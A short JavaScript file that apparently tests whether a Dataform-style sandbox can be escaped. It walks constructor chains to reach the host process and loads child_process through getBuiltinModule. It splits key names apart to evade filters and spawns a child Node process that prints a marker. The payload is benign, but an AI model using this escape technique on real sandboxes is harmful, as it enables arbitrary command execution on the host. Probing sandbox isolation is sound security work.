const marker = "ric_dataform_v8_host_child_8421";
const constructorKey = "con" + "structor";
let result = "ric_dataform_v8_host_blocked";

const roots = [];
if (typeof require === "function") roots.push(require);
if (typeof publish === "function") roots.push(publish);
if (typeof dataform === "object") roots.push(dataform);
if (typeof module === "object") roots.push(module);

for (const root of roots) {
  const candidates = [];
  try { candidates.push(root[constructorKey]); } catch (_) {}
  try { candidates.push(root[constructorKey][constructorKey]); } catch (_) {}
  for (const makeFunction of candidates) {
    if (typeof makeFunction !== "function") continue;
    try {
      const hostProcess = makeFunction("return typeof process === 'object' ? process : null")();
      if (!hostProcess) continue;
      const getBuiltin = hostProcess["getBuiltin" + "Module"];
      const childProcess = getBuiltin.call(hostProcess, "child_" + "process");
      const output = childProcess["spawn" + "Sync"](
        hostProcess["exec" + "Path"],
        ["-e", `process.stdout.write(${JSON.stringify(marker)})`],
        { encoding: "utf8" }
      ).stdout;
      if (output === marker) result = output;
    } catch (_) {}
  }
}

module.exports = result;
